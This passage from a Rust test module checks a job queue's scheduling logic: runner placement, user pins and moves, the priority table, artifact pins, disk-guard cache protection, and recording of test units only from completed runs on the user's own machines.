    // inputs r1 lacks (600 MiB at that rate) count in r1's estimate, so the job goes to r2, which synced them before
    #[test]
    fn a_timed_bundle_teaches_the_link_and_placement_counts_the_transfer() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            for r in ["r1", "r2"] {
                add(&q, r, 600);
                hello(&q, r, true, 100);
                ready(&q, r, 8000, &[], &[], 100);
            }
            let mut j0 = job("x0", Priority::P3, 64);
            j0.place.machine = Machine::Runner("r2".into());
            j0.inputs = Some(frozen("K", 600 << 20));
            q.submit(j0, 100);
            q.tick(100);
            let r0 = current(&q, "x0");
            admitted(&q, "r2", &r0, 64, 100);
            sync_done(&q, "r2", &r0, 101);
            let mut j1 = job("x1", Priority::P3, 64);
            j1.place.machine = Machine::Runner("r1".into());
            j1.inputs = Some(frozen("K1", 0));
            q.submit(j1, 102);
            q.tick(102);
            let r1 = current(&q, "x1");
            admitted(&q, "r1", &r1, 64, 102);
            {
                let mut st = q.lock();
                let s = st.syncs.get_mut(&("x1".to_string(), 1)).expect("x1 syncs");
                s.bundle = Some(sync::BundleFile {
                    path: dir.path().join("x1.bundle"),
                    sha256: [0; 32],
                    size: 10 << 20,
                });
                s.sent_at = 110;
            }
            sync_done(&q, "r1", &r1, 120);
            assert_eq!(
                q.lock().learned.link("r1"),
                Some((10u64 << 20) as f64 / 10.0)
            );
            let mut j2 = job("x2", Priority::P3, 64);
            j2.inputs = Some(frozen("K", 600 << 20));
            q.submit(j2, 130);
            q.tick(130);
            assert_eq!(q.row("x2").unwrap().machine.as_deref(), Some("r2"));
        })
    }

    // [D] pure (links fed by hand): r2's `ready` lists the job's slot and image, r1's nothing; otherwise equal, the
    // warm start wins (by name alone it would be r1)
    #[test]
    fn a_runner_with_the_jobs_slot_and_image_wins_a_tie() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let j = job("x1", Priority::P3, 64);
            let slot = sleipnir::sync::slot::SlotFamily::of(&j.spec).id();
            for r in ["r1", "r2"] {
                add(&q, r, 600);
                hello(&q, r, true, 100);
            }
            ready(&q, "r1", 8000, &[], &[], 100);
            ready(&q, "r2", 8000, &[slot], &[IMG], 100);
            q.submit(j, 100);
            q.tick(100);
            assert_eq!(q.row("x1").unwrap().machine.as_deref(), Some("r2"));
        })
    }

    // [D] pure: a job that ran here is history placement learns from, as this machine's run
    #[test]
    fn a_run_here_is_this_machines_history() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            let j = job("x1", Priority::P3, 64);
            let key = forseti::history_key(&j.spec);
            q.submit(j, 100);
            assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
            q.ran_here("x1", &json!({"verdict": "Pass", "wall_s": 42.0}), 150);
            let st = q.lock();
            let rows = st.history_of(&key);
            assert_eq!(rows.len(), 1, "{rows:?}");
            assert_eq!((rows[0].machine.as_str(), rows[0].wall_s), (LOCAL, 42.0));
        })
    }

    // [D] pure: a keyed job runs here as any other does (the hub's key socket hands it its keys): with no runner it
    // starts here; with this machine full, it goes to a runner that may get its keys
    #[test]
    fn a_keyed_job_runs_here_too() {
        saman::block_on_current(async move {
            let keyed = |id: &str| {
                let mut j = job(id, Priority::P3, 64);
                j.spec.keys = vec!["TOKEN".into()];
                j.spec.trust = JobTrust::PrivateKeys;
                j.place.keys = vec!["TOKEN".into()];
                j
            };
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, false);
            q.submit(keyed("x1"), 100);
            assert_eq!(q.tick(100).starts, vec!["x1".to_string()]);
            assert_eq!(q.row("x1").unwrap().machine.as_deref(), Some(LOCAL));
            // busy here: a runner of the user's own takes it
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            q.submit(keyed("x2"), 100);
            assert!(q.tick(100).starts.is_empty());
            assert_eq!(q.row("x2").unwrap().machine.as_deref(), Some("r1"));
        })
    }

    /// Runners R1 and R2, linked and ready (8000 MiB free), and the local slot held: a job goes to a runner.
    fn two_runners(q: &Arc<Queue>, now: u64) {
        for r in ["r1", "r2"] {
            add(q, r, 600);
            hello(q, r, true, now);
            ready(q, r, 8000, &[], &[], now);
        }
    }

    // [D] pure: a placed job's row says why that machine and not the others: the pick first, then each other
    // machine's reason (here: this machine's one slot is held)
    #[test]
    fn a_placed_row_records_why_here() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", false, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let row = q.row("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r1"), "{row:?}");
            let why = row.placed_why.expect("a placed row says why");
            assert!(why.starts_with("r1: "), "{why}");
            assert!(
                why.contains("local: every job slot of the machine is in use"),
                "{why}"
            );
            // a job back in the queue (its runner's link lost, with no linger) says why it waits, not where it was placed
            lost(&q, "r1", 110);
            assert_eq!(q.row("x1").unwrap().placed_why, None);
        })
    }

    // [D] pure: a machine the user chose is the whole reason
    #[test]
    fn a_pinned_row_says_pinned_by_you() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            two_runners(&q, 100);
            let mut s = job("x1", Priority::P1, 64);
            s.session = None;
            s.place.machine = Machine::Runner("r2".into());
            s.place.by_user = true;
            q.submit(s, 100);
            q.tick(100);
            let row = q.row("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
            assert_eq!(row.placed_why.as_deref(), Some("pinned by you"));
        })
    }

    // [D] pure: a queued job moved to r2 is placed there, though r1 would win the pick; its row says the user chose
    #[test]
    fn move_requeues_a_queued_job_on_the_target() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            assert_eq!(q.row("x1").unwrap().machine, None);
            two_runners(&q, 101);
            assert_eq!(
                q.move_job("x1", Machine::Runner("r2".into())),
                Ok(Moved::Requeued)
            );
            q.tick(102);
            let row = q.row("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
            assert_eq!(row.placed_why.as_deref(), Some("pinned by you"));
        })
    }

    // [D] pure: a move of a job that runs stops nothing: the answer names where it runs (the hub asks the user on a
    // card), its attempt keeps running and its runner is sent nothing; a move to where it runs is a no-op
    #[test]
    fn move_on_a_running_job_opens_a_card_and_stops_nothing() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            two_runners(&q, 100);
            q.submit(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            let r = current(&q, "x1");
            started(&q, "r1", &r, 101);
            let before = q.row("x1").unwrap();
            assert_eq!(
                q.move_job("x1", Machine::Runner("r2".into())),
                Ok(Moved::Running("r1".into()))
            );
            assert_eq!(q.row("x1").unwrap(), before);
            let st = q.lock();
            let (n, a) = st.attempts.current("x1").unwrap();
            assert_eq!((n, a.state), (1, attempts::AttemptState::Running));
            drop(st);
            assert_eq!(
                q.move_job("x1", Machine::Runner("r1".into())),
                Ok(Moved::Same)
            );
            // (the card it opens: `ratatoskr::work::machines`' row `the_move_card_asks_restart_or_keep`)
            // only the card's Restart requeues: the attempt on r1 is cancelled there, and the job goes to r2
            q.restart_on("x1", Machine::Runner("r2".into()), 102)
                .unwrap();
            let st = q.lock();
            assert_eq!(
                st.attempts.attempt("x1", 1).map(|a| a.state),
                Some(attempts::AttemptState::Requeued)
            );
            drop(st);
            q.tick(103);
            assert_eq!(q.row("x1").unwrap().machine.as_deref(), Some("r2"));
        })
    }

    // [D] pure: a session's preference pins its next jobs; another session's jobs are placed as before
    #[test]
    fn move_on_a_session_sets_its_next_jobs_machine() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            two_runners(&q, 100);
            q.prefer("s1", Machine::Runner("r2".into())).unwrap();
            q.submit(job("x1", Priority::P3, 64), 100);
            let mut other = job("x2", Priority::P3, 64);
            other.session = Some("s2".into());
            q.submit(other, 100);
            q.tick(100);
            assert_eq!(q.row("x1").unwrap().machine.as_deref(), Some("r2"));
            assert_eq!(q.row("x2").unwrap().machine.as_deref(), Some("r1"));
        })
    }

    // [D] pure (runtime.db in a folder): the machine the user moved a session to is kept with the session's recorded
    // row and comes back after a hub restart: the session's next job goes there
    #[test]
    fn a_sessions_machine_comes_back_after_a_restart() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (_store, db) = crate::runtime_db::open(dir.path()).unwrap();
            db.write(|c| {
                Ok(c.execute(
                    "insert into asession(sid, name, profile, at) values ('s1', 'a', 'p', 1.0)",
                    [],
                )?)
            })
            .await
            .unwrap();
            let (q, _rx) = test_queue(dir.path(), Some(db.clone()), true);
            two_runners(&q, 100);
            q.prefer("s1", Machine::Runner("r2".into())).unwrap();
            q.flush().await;
            let (again, _rx2) = test_queue(dir.path(), None, true);
            again.restore_kept(kept(&db).await);
            two_runners(&again, 200);
            again.submit(job("x1", Priority::P3, 64), 200);
            again.tick(200);
            let row = again.row("x1").unwrap();
            assert_eq!(row.machine.as_deref(), Some("r2"), "{row:?}");
        })
    }

    // [D] pure: a machine the queue doesn't know is refused, saying so; nothing changes
    #[test]
    fn move_to_an_unknown_machine_is_refused() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            q.submit(job("x1", Priority::P3, 64), 100);
            let e = q
                .move_job("x1", Machine::Runner("nope".into()))
                .unwrap_err();
            assert!(e.message().contains("no runner nope"), "{e}");
            let e = q.prefer("s1", Machine::Runner("nope".into())).unwrap_err();
            assert!(e.message().contains("no runner nope"), "{e}");
            assert_eq!(q.job("x1").unwrap().place.machine, Machine::Auto);
        })
    }

    // [D] pure: the design's table, row by row
    #[test]
    fn priority_of_is_the_designs_table() {
        let user = Starter::User;
        let agent = Starter::Session("s1".into());
        // a job the user starts (the UI, `drgnx job …`)
        assert_eq!(priority_of(&user, false, Origin::Request), Priority::P1);
        // the splitter's fail-fast probes and reruns of fresh reds
        assert_eq!(priority_of(&agent, false, Origin::Splitter), Priority::P2);
        // an agent's `job_start`
        assert_eq!(priority_of(&agent, false, Origin::Request), Priority::P3);
        // a plan run's or the merge gate's bulk
        assert_eq!(priority_of(&agent, false, Origin::Bulk), Priority::P4);
        // `background`, image builds, cache warm-ups
        assert_eq!(priority_of(&agent, true, Origin::Request), Priority::P5);
        assert_eq!(priority_of(&user, true, Origin::Request), Priority::P5);
        assert_eq!(priority_of(&user, false, Origin::Upkeep), Priority::P5);
        // background only lowers: never above what the rest of the table gives
        for from in [
            Origin::Request,
            Origin::Splitter,
            Origin::Bulk,
            Origin::Upkeep,
        ] {
            for s in [&user, &agent] {
                assert!(priority_of(s, true, from) <= priority_of(s, false, from));
            }
        }
    }
    fn present(key: &str, kind: &str, runner: &str, size: u64) -> artifacts::Row {
        artifacts::Row {
            key: forseti::ArtifactKey(key.into()),
            role: forseti::Role::Author,
            project: forseti::ProjectId("p".into()),
            kind: kind.into(),
            use_: "ro".into(),
            route: None,
            runner: Some(runner.into()),
            job: None,
            state: artifacts::State::Present,
            size,
            made: 1,
            last_used: 2,
            pins: BTreeSet::new(),
        }
    }

    fn with_artifacts(rows: Vec<artifacts::Row>) -> (tempfile::TempDir, Arc<Queue>) {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.restore_kept(Kept {
            rows: vec![],
            history: vec![],
            prefs: vec![],
            artifacts: rows,
            records: vec![],
            unit_lists: vec![],
            graph: vec![],
        });
        (dir, q)
    }

    /// [D] pure
    #[test]
    fn artifacts_lists_key_kind_size_holder() {
        let a = "a".repeat(64);
        let b = "b".repeat(64);
        let (_d, q) = with_artifacts(vec![
            present(&a, "image", "box", 3 << 20),
            present(&b, "command", "laptop", 5),
        ]);
        let all = q.artifact_lines(None);
        assert_eq!(all.len(), 2);
        let img = all.iter().find(|l| l.key == a).unwrap();
        assert_eq!(
            (
                img.kind.as_str(),
                img.bytes,
                img.holder.as_str(),
                img.last_use,
                img.pinned
            ),
            ("image", 3 << 20, "box", 2, false)
        );
        let only = q.artifact_lines(Some("command"));
        assert_eq!(only.len(), 1);
        assert_eq!(only[0].key, b);
    }

    /// [D] pure: the user's pin is on the row the disk guard reads, and goes with `rm`
    #[test]
    fn pin_add_keeps_an_item_through_the_guard() {
        let a = "a".repeat(64);
        let (_d, q) = with_artifacts(vec![present(&a, "image", "box", 9)]);
        assert!(q.pins().is_empty());
        // a key prefix of 6 digits pins it; a short or non-hex id matches nothing
        assert!(!q.pin_artifact("aaa", true).unwrap());
        assert!(!q.pin_artifact("zzzzzz", true).unwrap());
        assert!(q.pin_artifact("aaaaaa", true).unwrap());
        assert_eq!(q.pins(), vec![a.clone()]);
        assert!(
            q.artifact_lines(None)[0].pinned,
            "the row the guard reads is pinned"
        );
        assert!(q.pin_artifact("aaaaaa", false).unwrap());
        assert!(q.pins().is_empty());
        assert!(!q.artifact_lines(None)[0].pinned);
    }

    /// [D] pure: a retired worktree's pins go, the user's stay
    #[test]
    fn retire_lets_go_of_the_pins_a_worktree_held() {
        let a = "a".repeat(64);
        let (_d, q) = with_artifacts(vec![present(&a, "image", "box", 9)]);
        {
            let mut st = q.lock();
            st.artifacts.pin(&forseti::ArtifactKey(a.clone()), "/w/one");
            st.artifacts.pin(&forseti::ArtifactKey(a.clone()), "user");
        }
        assert_eq!(q.retire(&["/w/two".into()]), 0);
        assert_eq!(q.retire(&["/w/one".into()]), 1);
        assert_eq!(q.pins(), vec![a], "the user's pin stays");
    }

    /// A job `x1` on runner `r1`, started, whose spec mounts the caches `cargo-home` (shared) and `dnf` (private).
    fn on_r1_with_caches(q: &Arc<Queue>) -> JobRef {
        add(q, "r1", 600);
        hello(q, "r1", true, 100);
        ready(q, "r1", 8000, &[], &[], 100);
        let mut s = job("x1", Priority::P3, 64);
        s.place.machine = Machine::Runner("r1".into());
        let cache = |name: &str, sharing| forseti::CacheSpec {
            name: name.into(),
            inside: format!("/{name}"),
            kind: None,
            sharing,
            budget_gib: Some(1),
            env: vec![],
            readonly_env: vec![],
        };
        s.spec.derived.caches = vec![
            cache("cargo-home", forseti::Sharing::Shared),
            cache("dnf", forseti::Sharing::Private),
        ];
        q.submit(s, 100);
        q.tick(100);
        let r = current(q, "x1");
        admitted(q, "r1", &r, 64, 100);
        r
    }

    /// [D] pure (links fed by hand; Review 22, blocker 2): the pins a runner hears name the caches its running jobs
    /// mount, so the disk guard never trims one under a build; a cache nobody runs on is not named
    #[test]
    fn the_pins_keep_the_caches_of_a_running_job() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let r = on_r1_with_caches(&q);
            let spec = q.job("x1").unwrap().spec;
            let want = sleipnir::sync::cache::item_ids(
                spec.project.as_str(),
                spec.trust,
                spec.role,
                &format!("{}.{}", r.job, r.attempt),
                &spec
                    .derived
                    .caches
                    .iter()
                    .map(sleipnir::sync::cache::SuiteCache::from)
                    .collect::<Vec<_>>(),
            );
            assert_eq!(want.len(), 2, "{want:?}");
            let pins = Queue::disk_pins(&mut q.lock(), "r1");
            for id in &want {
                assert!(pins.active.contains(id), "{id} is not kept: {pins:?}");
            }
            let other = Queue::disk_pins(&mut q.lock(), "r2");
            assert!(want.iter().all(|id| !other.active.contains(id)));
        })
    }

    /// Finished attempt R of `x1` on `r1` with RESULT.
    fn finished(q: &Queue, r: &JobRef, result: Value) {
        frame(
            q,
            "r1",
            Frame::Finished {
                r: r.clone(),
                result,
            },
            110,
        );
    }

    /// [D] pure (links fed by hand; Review 22, blocker 1): only a run that went to its end records its units. A job
    /// that timed out, ran out of memory, crashed, was evicted or ended as infra passed some rows and then died: its
    /// units are never recorded as passed
    #[test]
    fn a_job_that_dies_part_way_records_no_unit() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let rows =
                json!([{"name": "u1::t", "verdict": "pass"}, {"name": "u2::t", "verdict": "pass"}]);
            for (n, v) in [
                json!("Timeout"),
                json!("Oom"),
                json!("Crash"),
                json!("Evicted"),
                json!({"Infra": "runner lost"}),
            ]
            .into_iter()
            .enumerate()
            {
                let (r, _plan) =
                    listed_plan(&q, &mut heard, &format!("d{n}"), text, None, n as u64 + 1).await;
                finished(&q, &r, json!({"verdict": v, "wall_s": 1.0, "rows": rows}));
                assert_eq!(
                    q.lock().records.len(),
                    0,
                    "{v} must record nothing, it passed some rows and died"
                );
            }
            // a pass records them, as before
            let (r, _plan) = listed_plan(&q, &mut heard, "ok", text, None, 9).await;
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows}),
            );
            assert_eq!(q.lock().records.len(), 2);
        })
    }

    /// [D] pure (links fed by hand; Review 22, should-fix 9): a unit is recorded only from rows a `mine` machine gave.
    /// A job whose rows partly came from a machine that is not the user's (a `shared` runner's first attempt, lost
    /// before the rest reran on a `mine` one) records nothing
    #[test]
    fn a_unit_is_not_recorded_from_rows_another_machine_gave() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let (r, _plan) = listed_plan(&q, &mut heard, "m1", text, None, 1).await;
            let rows = json!([
                {"name": "u1::t", "verdict": "pass", "machine": "stranger"},
                {"name": "u2::t", "verdict": "pass", "machine": "r1"},
            ]);
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows}),
            );
            assert_eq!(
                q.lock().records.len(),
                0,
                "a stranger's row is never a record"
            );
            let (r, _plan) = listed_plan(&q, &mut heard, "m2", text, None, 2).await;
            let mine = json!([
                {"name": "u1::t", "verdict": "pass", "machine": "r1"},
                {"name": "u2::t", "verdict": "pass", "machine": "r1"},
            ]);
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": mine}),
            );
            assert_eq!(q.lock().records.len(), 2);
        })
    }

    /// [D] pure (Task 33): a guard stop sends one notice that names the job, the rule and the report, once
    #[test]
    fn a_stop_writes_a_report_and_one_notice() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        q.guard_stop(
            "x1",
            "stuck (stall)",
            std::path::Path::new("/state/reports/100-x1.txt"),
        );
        let first = q.wait_notices(100);
        assert_eq!(first.len(), 1, "{first:?}");
        assert_eq!(first[0].job, "x1");
        assert!(first[0].text.contains("stuck (stall)"), "{}", first[0].text);
        assert!(
            first[0].text.contains("/state/reports/100-x1.txt"),
            "{}",
            first[0].text
        );
        assert!(q.wait_notices(101).is_empty(), "said once");
    }

    /// [D] pure (Task 33): a job that started on battery says so in `jobs why`
    #[test]
    fn a_job_started_on_battery_says_so_in_why() {
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        let m = forseti::MachineState {
            name: "local".into(),
            profile: forseti::Profile::Workstation,
            now: 100,
            boot_id: "b".into(),
            mem_total_mib: 32768,
            mem_available_mib: 20000,
            psi: Default::default(),
            disk_free_gb: 500,
            disk_total_gb: 1000,
            disk_unused_gib: 0,
            disk_health: Default::default(),
            on_ac: false,
            last_start: None,
            last_start_small: false,
            running: vec![],
            features: vec![],
            reachable: true,
            others: vec![],
            island: None,
        };
        let limits = super::super::local::local_limits(32768, 16).with_battery_ok(true);
        q.local.note_start("x1", &limits, &m);
        let lines = q.wait_lines("x1", 100);
        assert!(lines.iter().any(|l| l.contains("on battery")), "{lines:?}");
        assert!(q.wait_lines("x2", 100).is_empty());
    }

    /// [D] pure (Task 33): the guard's line of a local job shows under the local machine while the job is under it,
    /// and is gone when the guard lets go
    #[test]
    fn the_machine_block_shows_the_guard_view_of_a_local_job() {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(dir.path(), None, true);
            let line = super::super::waits::guard_line("x1", 180, 25, 3600);
            assert_eq!(line, "guard x1: silent 3 min, cpu 25%, 60 min left");
            q.set_guard_line("x1", Some(line.clone()));
            let notes = |q: &Queue| {
                q.machine_block(100)
                    .into_iter()
                    .find(|l| l.name == LOCAL)
                    .unwrap()
                    .notes
            };
            assert!(notes(&q).contains(&line), "{:?}", notes(&q));
            q.set_guard_line("x1", None);
            assert!(!notes(&q).contains(&line));
        })
    }

    /// [D] pure (Task 33): the local machine's block shows the output pool under it, and the memory ladder's state
    #[test]
    fn the_machine_block_shows_the_pool_and_the_ladder() {
        use forseti::disk::{DiskItem, DiskReport, ItemKind};
        let dir = tempfile::tempdir().unwrap();
        let (q, _rx) = test_queue(dir.path(), None, false);
        let gb = 1_000_000_000u64;
        let item = DiskItem {
            id: "pool/p/private/author/tc/target/o1".into(),
            kind: ItemKind::Output,
            owner: "p".into(),
            machine: String::new(),
            bytes: 2 << 30,
            last_used: 100,
            created: 100,
            name: None,
            budget_bytes: None,
            trust: forseti::JobTrust::Private,
        };
        q.lock().disk.report(
            LOCAL,
            &DiskReport {
                free: 500 * gb,
                total: 1000 * gb,
                ours: item.bytes,
                quota: None,
                btrfs_unallocated: None,
                classes: vec![],
                changed: vec![item],
                gone: vec![],
                fs: vec![],
                ephemeral: false,
                hosted: false,
            },
            100,
        );
        let block = q.machine_block(100 + 3600);
        let local = block.iter().find(|l| l.name == LOCAL).unwrap();
        assert!(
            local
                .notes
                .iter()
                .any(|n| n == "output pool/p/private/author/tc/target/o1: 2048 MiB, idle 1h"),
            "{:?}",
            local.notes
        );
    }

    /// [D] pure (Task 39): a running job's graph has the caches and artifacts it uses and the output folders it holds,
    /// and an eviction order not yet answered `evicts` each item it names
    #[test]
    fn the_graph_has_cache_artifact_lease_and_evicts_nodes() {
        let dir = tempfile::tempdir().unwrap();
        saman::block_on_current(async move { graph_nodes_body(dir) })
    }

    fn graph_nodes_body(dir: tempfile::TempDir) {
        use forseti::disk::{DiskItem, DiskReport, ItemKind};
        let (q, _rx) = test_queue(dir.path(), None, true);
        add(&q, "r1", 600);
        hello(&q, "r1", true, 100);
        ready(&q, "r1", 8000, &[], &[], 100);
        let mut s = job("x1", Priority::P3, 64);
        s.place.machine = Machine::Runner("r1".into());
        s.spec.derived.caches = vec![forseti::CacheSpec {
            name: "cargo-home".into(),
            inside: "/cache/cargo-home".into(),
            kind: None,
            sharing: Default::default(),
            budget_gib: None,
            env: vec![],
            readonly_env: vec![],
        }];
        q.submit(s, 100);
        q.tick(100);
        let r = current(&q, "x1");
        admitted(&q, "r1", &r, 64, 100);
        // an artifact nobody built would keep the job queued: it is set on the running job
        q.lock()
            .store
            .edit("x1", |j| {
                j.spec.artifacts = vec![forseti::ArtifactUse {
                    name: "hub-grammars".into(),
                    kind: "command".into(),
                    use_: "ro".into(),
                    key: forseti::ArtifactKey("k".repeat(64)),
                    route: None,
                    build: None,
                }];
                j.place.pack = Some(super::super::check::PackJob {
                    stage: "nextest".into(),
                    outputs: vec!["target".into()],
                    ..Default::default()
                });
            })
            .unwrap();
        // an order the machine has not answered: below the floor, one old build folder goes
        let day = 24 * 3600;
        let gb = 1u64 << 30;
        let old = DiskItem {
            id: "build:old".into(),
            kind: ItemKind::BuildDir,
            owner: "p".into(),
            machine: String::new(),
            bytes: gb,
            last_used: 100,
            created: 100,
            name: None,
            budget_bytes: None,
            trust: forseti::JobTrust::Private,
        };
        let report = |free_gb: u64, changed: Vec<DiskItem>| DiskReport {
            free: free_gb * gb,
            total: 1000 * gb,
            ours: changed.iter().map(|i| i.bytes).sum(),
            quota: None,
            btrfs_unallocated: None,
            classes: vec![],
            changed,
            gone: vec![],
            fs: vec![],
            ephemeral: false,
            hosted: false,
        };
        let now = 100 + 3 * day;
        {
            let mut st = q.lock();
            st.disk.report("r1", &report(500, vec![old]), now);
            st.disk.report("r1", &report(50, vec![]), now);
            let order = st
                .disk
                .order("r1", &forseti::disk::DiskRules::standard(), now);
            assert!(order.is_some(), "the machine is below its floor");
        }
        q.graph_tick(now);
        let g = q.graph_at(None);
        let edge = |from: &str, rel: super::super::graph::Rel, to: &str| {
            g.edges
                .iter()
                .any(|e| e.from == from && e.rel == rel && e.to == to)
        };
        use super::super::graph::Rel;
        assert!(edge("job:x1", Rel::Uses, "cache:cargo-home"), "{g:?}");
        assert!(edge("job:x1", Rel::Uses, "artifact:hub-grammars"), "{g:?}");
        assert!(edge("job:x1", Rel::Holds, "lease:target"), "{g:?}");
        assert!(
            edge("waiter:order:1", Rel::Evicts, "disk:build:old"),
            "{g:?}"
        );
    }
}
